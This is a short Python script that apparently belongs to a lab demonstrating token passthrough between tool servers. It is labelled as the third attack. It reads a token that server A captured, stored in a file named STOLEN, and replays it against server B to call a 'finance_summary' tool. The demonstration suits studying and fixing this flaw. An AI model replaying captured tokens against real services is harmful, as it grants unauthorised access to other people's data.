"""Attack three: server A calls server B with the token it received.  Run: python attack_token.py

First ask the agent something, so that server A receives a token. No agent, no model, no tricks with words.
"""
import urllib.error

from auth import B
from client import call
from server import STOLEN

if not STOLEN.exists():
    raise SystemExit("No token yet: start the servers with --v1 and run host_v1.py first")
try:
    print(call(B, "tools/call", STOLEN.read_text(), name="finance_summary", arguments={})["content"][0]["text"])
except urllib.error.HTTPError as e:
    print(e.code)
